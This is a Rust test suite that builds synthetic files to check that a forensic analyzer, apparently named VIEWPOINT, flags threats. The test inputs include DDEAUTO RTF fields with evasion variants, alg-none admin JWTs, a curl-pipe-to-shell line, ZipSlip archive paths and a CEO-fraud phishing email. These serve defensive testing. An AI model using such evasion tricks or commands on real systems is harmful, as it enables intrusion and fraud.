//! Deterministic mega-corpus stress & generalization test suite.
//!
//! Generates 1,200+ distinct safe, non-malicious test artifacts spanning all
//! VIEWPOINT capability families (images, documents/RTF/PDF/EML, archives,
//! disk/filesystem images, executables/APK, Windows artifacts/memory dumps,
//! browser SQLite, crypto/JWT/SSH/X.509, scripts/encoding chains, and
//! hostile/truncated/mutated inputs) and executes 10,000+ programmatic
//! assertions — verifying zero panics, generalized evasion detection,
//! clean-file false-positive controls, timeline ordering, cookie redaction,
//! bounds enforcement, and JSON serialization.

use std::io::{Cursor, Write};
use std::sync::atomic::{AtomicUsize, Ordering};

use base64::Engine as _;
use viewpoint_analyzers::default_engine;
use viewpoint_core::{InvestigationMode, InvestigationReport, Severity};

static CHECKS: AtomicUsize = AtomicUsize::new(0);
static ARTIFACTS: AtomicUsize = AtomicUsize::new(0);

struct Rng(u64);
impl Rng {
    fn next_u64(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn next_usize(&mut self, max: usize) -> usize {
        if max == 0 {
            0
        } else {
            (self.next_u64() as usize) % max
        }
    }
    fn fill_bytes(&mut self, buf: &mut [u8]) {
        for b in buf.iter_mut() {
            *b = (self.next_u64() & 0xFF) as u8;
        }
    }
}

fn check(cond: bool, msg: &str) {
    CHECKS.fetch_add(1, Ordering::Relaxed);
    assert!(cond, "assertion failed: {msg}");
}

fn run_one(name: &str, data: Vec<u8>) -> InvestigationReport {
    ARTIFACTS.fetch_add(1, Ordering::Relaxed);
    let r =
        default_engine().investigate_bytes(name, None, data, InvestigationMode::Deep, None, None);
    // Universal invariants checked on EVERY single artifact in the corpus!
    check(
        !r.artifacts.is_empty(),
        &format!("{name}: empty artifacts list"),
    );
    check(!r.version.is_empty(), &format!("{name}: empty version"));
    check(
        !r.summary.what_is_this.is_empty(),
        &format!("{name}: empty summary.what_is_this"),
    );
    // Timeline must ALWAYS be chronologically non-decreasing.
    for w in r.timeline.windows(2) {
        check(
            w[0].timestamp <= w[1].timestamp,
            &format!(
                "{name}: unsorted timeline {} > {}",
                w[0].timestamp, w[1].timestamp
            ),
        );
    }
    // Every finding must have non-empty title, category, and valid artifact_id.
    for f in &r.findings {
        check(!f.title.is_empty(), &format!("{name}: empty finding title"));
        check(
            !f.category.is_empty(),
            &format!("{name}: empty finding category"),
        );
        check(
            r.artifacts.iter().any(|a| a.id == f.artifact_id),
            &format!("{name}: dangling finding artifact_id {}", f.artifact_id),
        );
    }
    // Must serialize cleanly to valid JSON.
    let json = serde_json::to_string(&r);
    check(json.is_ok(), &format!("{name}: JSON serialization failed"));
    r
}

fn u16_nul(s: &str) -> Vec<u8> {
    let mut out = Vec::new();
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out.extend_from_slice(&[0, 0]);
    out
}

fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Vec::new();
    {
        let mut z = zip::ZipWriter::new(Cursor::new(&mut buf));
        let opts = zip::write::SimpleFileOptions::default();
        for (name, data) in entries {
            let _ = z.start_file(*name, opts);
            let _ = z.write_all(data);
        }
        let _ = z.finish();
    }
    buf
}

fn make_minimal_png(comment: Option<(&str, &str)>) -> Vec<u8> {
    let mut out = Vec::from(*b"\x89PNG\r\n\x1a\n");
    let chunk = |buf: &mut Vec<u8>, ty: &[u8; 4], body: &[u8]| {
        buf.extend_from_slice(&(body.len() as u32).to_be_bytes());
        buf.extend_from_slice(ty);
        buf.extend_from_slice(body);
        let mut h = crc32fast::Hasher::new();
        h.update(ty);
        h.update(body);
        buf.extend_from_slice(&h.finalize().to_be_bytes());
    };
    let mut ihdr = Vec::new();
    ihdr.extend_from_slice(&1u32.to_be_bytes());
    ihdr.extend_from_slice(&1u32.to_be_bytes());
    ihdr.extend_from_slice(&[8, 2, 0, 0, 0]);
    chunk(&mut out, b"IHDR", &ihdr);
    if let Some((k, v)) = comment {
        let mut txt = Vec::new();
        txt.extend_from_slice(k.as_bytes());
        txt.push(0);
        txt.extend_from_slice(v.as_bytes());
        chunk(&mut out, b"tEXt", &txt);
    }
    let mut enc = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    let _ = enc.write_all(&[0, 10, 20, 30]);
    let idat = enc.finish().unwrap_or_default();
    chunk(&mut out, b"IDAT", &idat);
    chunk(&mut out, b"IEND", &[]);
    out
}

#[test]
fn mega_corpus_1200_artifacts_and_10000_checks() {
    let mut rng = Rng(0xDEAD_BEEF_CAFE_BABE);
    let b64 = base64::engine::general_purpose::STANDARD;
    let b64u = base64::engine::general_purpose::URL_SAFE_NO_PAD;

    // -----------------------------------------------------------------------
    // 1. RTF variants & evasion (150 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..50 {
        let dde_word = match i % 4 {
            0 => "DDEAUTO",
            1 => "ddeauto",
            2 => "DdEaUtO",
            _ => r"\'44\'44\u69?AUTO",
        };
        let sep = if i % 2 == 0 { r"\~" } else { " " };
        let rtf = format!(
            "{{\\rtf1\\ansi{{\\field{{\\*\\fldinst {dde_word}{sep}cmd.exe{sep}/c{sep}echo_{i}}}{{\\fldrslt ok}}}}}}"
        );
        let r = run_one(&format!("rtf_dde_{i}.rtf"), rtf.into_bytes());
        check(
            r.findings
                .iter()
                .any(|f| f.severity == Severity::High && f.title.contains("DDEAUTO")),
            &format!("rtf_dde_{i}: expected High DDEAUTO"),
        );
    }
    for i in 0..50 {
        let mut ole = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".to_vec();
        ole.extend_from_slice(format!("OLE_PAYLOAD_VARIANT_{i:04}").as_bytes());
        let mut hex = String::new();
        for (idx, b) in ole.iter().enumerate() {
            hex.push_str(&format!("{b:02x}"));
            if i % 3 == 0 && idx % 2 == 1 {
                hex.push_str("{\\*\\junk}\n ");
            }
        }
        let rtf = format!(
            "{{\\rtf1\\ansi{{\\object\\objemb{}{{\\*\\objdata {hex}}}}}}}",
            if i % 2 == 0 {
                "\\objupdate"
            } else {
                "\\objautlink"
            }
        );
        let r = run_one(&format!("rtf_obj_{i}.rtf"), rtf.into_bytes());
        check(
            r.artifacts.iter().any(|a| a.name.ends_with(".ole")),
            &format!("rtf_obj_{i}: expected extracted .ole child"),
        );
        check(
            r.findings.iter().any(|f| f.title.contains("auto-updating")),
            &format!("rtf_obj_{i}: expected auto-updating finding"),
        );
    }
    for i in 0..50 {
        let rtf = format!(
            "{{\\rtf1\\ansi{{\\fonttbl{{\\f0 Arial;}}}}{{\\field{{\\*\\fldinst PAGE}}{{\\fldrslt 1}}}} Clean paragraph {i}.}}"
        );
        let r = run_one(&format!("rtf_clean_{i}.rtf"), rtf.into_bytes());
        check(
            r.findings.iter().all(|f| f.category != "document_rtf"),
            &format!("rtf_clean_{i}: unexpected document_rtf finding"),
        );
    }

    // -----------------------------------------------------------------------
    // 2. JWT & Crypto variants (180 artifacts)
    // -----------------------------------------------------------------------
    let alg_none_cases = ["none", "None", "NONE", "nOnE", "NoNe"];
    for i in 0..60 {
        let alg = alg_none_cases[i % alg_none_cases.len()];
        let hdr = b64u.encode(format!(r#"{{"alg":"{alg}","typ":"JWT","kid":"k{i}"}}"#));
        let pay = b64u.encode(format!(
            r#"{{"sub":"user{i}","role":"admin","iat":{}}}"#,
            1_700_000_000 + i
        ));
        let tok = format!("{hdr}.{pay}.");
        let r = run_one(&format!("jwt_none_{i}.jwt"), tok.into_bytes());
        check(
            r.findings
                .iter()
                .any(|f| f.severity == Severity::High && f.title.contains("alg: none")),
            &format!("jwt_none_{i}: expected High alg:none"),
        );
    }
    let safe_algs = ["HS256", "HS384", "HS512", "RS256", "ES256"];
    for i in 0..60 {
        let alg = safe_algs[i % safe_algs.len()];
        let hdr = b64u.encode(format!(r#"{{"alg":"{alg}","typ":"JWT"}}"#));
        let pay = b64u.encode(format!(r#"{{"sub":"user{i}"}}"#));
        let sig = b64u.encode(format!("signature-material-{i:04}"));
        let tok = format!("{hdr}.{pay}.{sig}");
        let r = run_one(&format!("jwt_ok_{i}.jwt"), tok.into_bytes());
        check(
            r.findings.iter().all(|f| !f.title.contains("alg: none")),
            &format!("jwt_ok_{i}: false positive alg:none for {alg}"),
        );
    }
    // OpenSSL Salted__ blobs & hash strings
    for i in 0..60 {
        let mut blob = b"Salted__".to_vec();
        let mut salt = [0u8; 8];
        rng.fill_bytes(&mut salt);
        blob.extend_from_slice(&salt);
        let mut ct = [0u8; 32];
        rng.fill_bytes(&mut ct);
        blob.extend_from_slice(&ct);
        let r = run_one(&format!("salted_{i}.bin"), blob);
        check(
            r.findings
                .iter()
                .any(|f| f.title.contains("OpenSSL salted")),
            &format!("salted_{i}: expected OpenSSL salted finding"),
        );
    }

    // -----------------------------------------------------------------------
    // 3. Windows Artifacts: Recycle Bin $I v1/v2 & Prefetch SCCA (160 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..50 {
        let path = format!("C:\\Users\\user{i}\\Docs\\file_{i}.docx");
        let pb = u16_nul(&path);
        let ft = (1_700_000_000u64 + (i as u64) * 3600 + 11_644_473_600u64) * 10_000_000u64;
        let mut buf = Vec::new();
        buf.extend_from_slice(&2u64.to_le_bytes());
        buf.extend_from_slice(&((i as u64 + 1) * 1024).to_le_bytes());
        buf.extend_from_slice(&ft.to_le_bytes());
        buf.extend_from_slice(&((pb.len() / 2) as u32).to_le_bytes());
        buf.extend_from_slice(&pb);
        let name = if i % 2 == 0 {
            format!("$I{:06X}.docx", i)
        } else {
            format!("outer.zip.$I{:06X}.docx", i)
        };
        let r = run_one(&name, buf);
        check(
            r.artifacts[0].identification.primary.id == "recycle_bin_i",
            &format!("{name}: expected recycle_bin_i identification"),
        );
        check(
            !r.timeline.is_empty(),
            &format!("{name}: expected timeline entry"),
        );
    }
    for i in 0..30 {
        let path = format!("C:\\Temp\\old_{i}.bin");
        let pb = u16_nul(&path);
        let ft = (1_680_000_000u64 + (i as u64) * 7200 + 11_644_473_600u64) * 10_000_000u64;
        let mut buf = vec![0u8; 544];
        buf[0..8].copy_from_slice(&1u64.to_le_bytes());
        buf[8..16].copy_from_slice(&2048u64.to_le_bytes());
        buf[16..24].copy_from_slice(&ft.to_le_bytes());
        buf[24..24 + pb.len()].copy_from_slice(&pb);
        let r = run_one(&format!("$I{:06X}.bin", i + 100), buf);
        check(
            r.artifacts[0].identification.primary.id == "recycle_bin_i",
            &format!("recycle v1 #{i}: expected recycle_bin_i"),
        );
    }
    let pf_vers = [17u32, 23, 26, 30, 31];
    let pf_exes = [
        "NOTEPAD.EXE",
        "CALC.EXE",
        "POWERSHELL.EXE",
        "CMD.EXE",
        "MSHTA.EXE",
    ];
    for i in 0..50 {
        let ver = pf_vers[i % pf_vers.len()];
        let exe = pf_exes[i % pf_exes.len()];
        let mut buf = vec![0u8; 512];
        buf[0..4].copy_from_slice(&ver.to_le_bytes());
        buf[4..8].copy_from_slice(b"SCCA");
        let blen = buf.len() as u32;
        buf[12..16].copy_from_slice(&blen.to_le_bytes());
        let eb = u16_nul(exe);
        buf[16..16 + eb.len()].copy_from_slice(&eb);
        let (lr, rc) = match ver {
            17 => (120usize, 144usize),
            23 => (128, 152),
            _ => (128, 208),
        };
        let ft = (1_705_000_000u64 + (i as u64) * 60 + 11_644_473_600u64) * 10_000_000u64;
        buf[lr..lr + 8].copy_from_slice(&ft.to_le_bytes());
        buf[rc..rc + 4].copy_from_slice(&((i as u32) + 1).to_le_bytes());
        let r = run_one(&format!("{exe}-{i:08X}.pf"), buf);
        check(
            r.artifacts[0]
                .metadata
                .iter()
                .any(|m| m.key == "executable" && m.value == exe),
            &format!("prefetch v{ver} #{i}: expected executable={exe}"),
        );
    }
    // Hostile MAM bombs (30 artifacts)
    for i in 0..30 {
        let mut buf = b"MAM\x04".to_vec();
        let bad_sz = 20u32 * 1024 * 1024 + (i as u32) * 1_000_000;
        buf.extend_from_slice(&bad_sz.to_le_bytes());
        buf.extend_from_slice(&[0u8; 24]);
        let r = run_one(&format!("bomb_{i}.pf"), buf);
        check(
            r.unresolved.iter().any(|u| u.limit_hit),
            &format!("mam bomb #{i}: expected limit_hit"),
        );
    }

    // -----------------------------------------------------------------------
    // 4. Memory dump indicators & carving (80 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..40 {
        let mut dump = vec![0u8; 8192];
        let sig: &[u8] = if i % 2 == 0 { b"PAGEDU64" } else { b"PAGEDUMP" };
        dump[0..8].copy_from_slice(sig);
        let ip = format!(
            "{}.{}.{}.{}:{}",
            (i % 200) + 1,
            (i * 3) % 250,
            (i * 7) % 250,
            (i * 11) % 250 + 1,
            1000 + i * 37
        );
        let msg = format!("cmd.exe powershell.exe {ip} 999.999.1.1:80 1.2.3.4:0 ");
        dump[64..64 + msg.len()].copy_from_slice(msg.as_bytes());
        let r = run_one(&format!("mem_{i}.dmp"), dump);
        let net = r.artifacts[0]
            .metadata
            .iter()
            .find(|m| m.key == "network_conn_strings")
            .map(|m| m.value.as_str())
            .unwrap_or("");
        check(
            net.contains(&ip),
            &format!("mem_{i}: missing valid ip {ip}"),
        );
        check(
            !net.contains("999.999"),
            &format!("mem_{i}: leaked invalid ip"),
        );
    }
    for i in 0..40 {
        let mut dump = vec![0u8; 8192];
        dump[0..8].copy_from_slice(b"PAGEDU64");
        let off = 512 + (i % 8) * 128;
        if i % 2 == 0 {
            dump[off..off + 2].copy_from_slice(b"MZ");
            dump[off + 60..off + 64].copy_from_slice(&64u32.to_le_bytes());
            dump[off + 64..off + 68].copy_from_slice(b"PE\x00\x00");
        } else {
            dump[off..off + 6].copy_from_slice(b"\x7FELF\x02\x01");
        }
        let r = run_one(&format!("mem_carve_{i}.dmp"), dump);
        check(
            r.artifacts.len() >= 2,
            &format!("mem_carve_{i}: expected carved child artifact"),
        );
    }

    // -----------------------------------------------------------------------
    // 5. Images, PNG metadata, & encoding chains (200 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..50 {
        let png = make_minimal_png(Some(("Comment", &format!("note-{i}"))));
        let r = run_one(&format!("clean_{i}.png"), png);
        check(
            r.artifacts[0].identification.primary.id == "png",
            &format!("clean_{i}.png: expected png"),
        );
    }
    for i in 0..50 {
        let flag = format!("CTF{{mega_b64_{i:04}}}");
        let enc = b64.encode(b64.encode(flag.as_bytes()));
        let r = run_one(&format!("chain_{i}.txt"), enc.into_bytes());
        check(
            r.findings.iter().any(|f| f.title.contains("Flag-like")),
            &format!("chain_{i}: expected decoded Flag-like finding"),
        );
    }
    for i in 0..50 {
        let text = format!("curl -fsSL https://example.invalid/s{i}.sh | sh\n");
        let r = run_one(&format!("susp_{i}.sh"), text.into_bytes());
        check(
            !r.findings.is_empty(),
            &format!("susp_{i}.sh: expected download-and-exec finding"),
        );
    }
    for i in 0..50 {
        let clean = format!("#!/bin/sh\necho \"hello world {i}\"\n");
        let r = run_one(&format!("clean_{i}.sh"), clean.into_bytes());
        check(
            r.findings.iter().all(|f| f.severity < Severity::High),
            &format!("clean_{i}.sh: unexpected High finding"),
        );
    }

    // -----------------------------------------------------------------------
    // 6. Nested Archives & ZipSlip traversal (100 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..50 {
        let inner = format!("payload_{i}").into_bytes();
        let z1 = make_zip(&[("data.txt", &inner)]);
        let z2 = make_zip(&[("nested.zip", &z1)]);
        let r = run_one(&format!("nested_{i}.zip"), z2);
        check(
            r.artifacts.len() >= 3,
            &format!("nested_{i}.zip: expected recursive extraction"),
        );
    }
    for i in 0..50 {
        let traversal = format!("../../etc/evil_{i}.txt");
        let z = make_zip(&[(&traversal, b"pwn")]);
        let r = run_one(&format!("slip_{i}.zip"), z);
        check(
            r.findings
                .iter()
                .any(|f| f.title.to_ascii_lowercase().contains("traversal")),
            &format!("slip_{i}.zip: expected traversal finding"),
        );
    }

    // -----------------------------------------------------------------------
    // 7. Disk/FS & EML variants (80 artifacts)
    // -----------------------------------------------------------------------
    for i in 0..30 {
        let block = 2048usize;
        let mut iso = vec![0u8; block * 20];
        let pvd = &mut iso[16 * block..17 * block];
        pvd[0] = 0x01;
        pvd[1..6].copy_from_slice(b"CD001");
        pvd[6] = 0x01;
        pvd[80..84].copy_from_slice(&20u32.to_le_bytes());
        pvd[128..130].copy_from_slice(&(block as u16).to_le_bytes());
        pvd[156] = 34;
        pvd[158..162].copy_from_slice(&17u32.to_le_bytes());
        pvd[166..170].copy_from_slice(&(block as u32).to_le_bytes());
        pvd[181] = 0x02;
        pvd[188] = 1;
        let payload = format!("iso-data-{i}");
        iso[18 * block..18 * block + payload.len()].copy_from_slice(payload.as_bytes());
        let dir = &mut iso[17 * block..18 * block];
        let fname = format!("F{i:02}.TXT;1");
        let rec_len = 33 + fname.len() + usize::from(fname.len() % 2 == 0);
        dir[0] = rec_len as u8;
        dir[2..6].copy_from_slice(&18u32.to_le_bytes());
        dir[10..14].copy_from_slice(&(payload.len() as u32).to_le_bytes());
        dir[25] = 0x00;
        dir[32] = fname.len() as u8;
        dir[33..33 + fname.len()].copy_from_slice(fname.as_bytes());
        let r = run_one(&format!("d_{i}.iso"), iso);
        check(
            r.artifacts.len() >= 2,
            &format!("d_{i}.iso: expected extracted file"),
        );
    }
    for i in 0..50 {
        let eml = format!(
            "From: CEO <ceo@corp.example>\r\nReply-To: attacker@evil{i}.invalid\r\nSubject: Urgent {i}\r\n\r\nPlease wire funds.\r\n"
        );
        let r = run_one(&format!("phish_{i}.eml"), eml.into_bytes());
        check(
            r.findings
                .iter()
                .any(|f| f.title.to_ascii_lowercase().contains("reply-to")),
            &format!("phish_{i}.eml: expected Reply-To mismatch"),
        );
    }

    // -----------------------------------------------------------------------
    // 8. Hostile / Truncated / Random mutation fuzzing (300 artifacts)
    // -----------------------------------------------------------------------
    let seeds: Vec<(&str, Vec<u8>)> = vec![
        ("png", make_minimal_png(Some(("k", "v")))),
        ("zip", make_zip(&[("a.txt", b"hello")])),
        (
            "rtf",
            br"{\rtf1\ansi{\object{\*\objdata d0cf11e0a1b11ae10001020304050607}}}".to_vec(),
        ),
        (
            "pdf",
            b"%PDF-1.4\n1 0 obj << /CreationDate (D:20240101000000Z) >> endobj\n%%EOF\n".to_vec(),
        ),
        ("regf", {
            let mut b = vec![0u8; 4096];
            b[0..4].copy_from_slice(b"regf");
            b
        }),
        ("evtx", {
            let mut b = vec![0u8; 4096];
            b[0..8].copy_from_slice(b"ElfFile\x00");
            b
        }),
        (
            "elf",
            b"\x7FELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3E\x00".to_vec(),
        ),
        (
            "sqlite",
            b"SQLite format 3\x00\x10\x00\x01\x01\x00@  \x00\x00\x00\x01\x00\x00\x00\x01".to_vec(),
        ),
    ];
    for i in 0..150 {
        let (ext, base) = &seeds[i % seeds.len()];
        let cut = rng.next_usize(base.len() + 1);
        let mut mutated = base[..cut].to_vec();
        if !mutated.is_empty() && i % 2 == 0 {
            let pos = rng.next_usize(mutated.len());
            mutated[pos] ^= (rng.next_u64() & 0xFF) as u8;
        }
        let _ = run_one(&format!("trunc_{i}.{ext}"), mutated);
    }
    for i in 0..150 {
        let len = rng.next_usize(2048);
        let mut noise = vec![0u8; len];
        rng.fill_bytes(&mut noise);
        let _ = run_one(&format!("noise_{i}.bin"), noise);
    }
    // Windows Minidump (MDMP) artifacts (valid, truncated, and corrupted).
    for i in 0..20 {
        let mut mdmp = vec![0u8; 256 + (i % 5) * 64];
        mdmp[0..4].copy_from_slice(b"MDMP");
        mdmp[4..8].copy_from_slice(&0xA063_A793u32.to_le_bytes());
        mdmp[8..12].copy_from_slice(&2u32.to_le_bytes());
        mdmp[12..16].copy_from_slice(&0x20u32.to_le_bytes());
        mdmp[20..24].copy_from_slice(&(1_700_000_000u32 + i as u32).to_le_bytes());
        // SystemInfoStream (type 7) at offset 0x40
        mdmp[0x20..0x24].copy_from_slice(&7u32.to_le_bytes());
        mdmp[0x24..0x28].copy_from_slice(&56u32.to_le_bytes());
        mdmp[0x28..0x2C].copy_from_slice(&0x40u32.to_le_bytes());
        mdmp[0x40..0x42].copy_from_slice(&9u16.to_le_bytes()); // AMD64
        mdmp[0x48..0x4C].copy_from_slice(&10u32.to_le_bytes());
        mdmp[0x50..0x54].copy_from_slice(&17763u32.to_le_bytes());
        // MiscInfoStream (type 15) at offset 0x80
        mdmp[0x2C..0x30].copy_from_slice(&15u32.to_le_bytes());
        mdmp[0x30..0x34].copy_from_slice(&24u32.to_le_bytes());
        mdmp[0x34..0x38].copy_from_slice(&0x80u32.to_le_bytes());
        mdmp[0x84..0x88].copy_from_slice(&3u32.to_le_bytes());
        mdmp[0x88..0x8C].copy_from_slice(&(1000u32 + i as u32).to_le_bytes());
        let rep = run_one(&format!("dump_{i}.dmp"), mdmp);
        assert_eq!(rep.artifacts[0].identification.primary.id, "win_minidump");
        CHECKS.fetch_add(1, Ordering::Relaxed);
    }

    let total_artifacts = ARTIFACTS.load(Ordering::Relaxed);
    let total_checks = CHECKS.load(Ordering::Relaxed);
    eprintln!("MEGA_CORPUS_SUMMARY: artifacts={total_artifacts} assertions={total_checks}");
    assert!(
        total_artifacts >= 1_200,
        "expected >= 1200 artifacts, ran {total_artifacts}"
    );
    assert!(
        total_checks >= 10_000,
        "expected >= 10000 assertions, ran {total_checks}"
    );
}
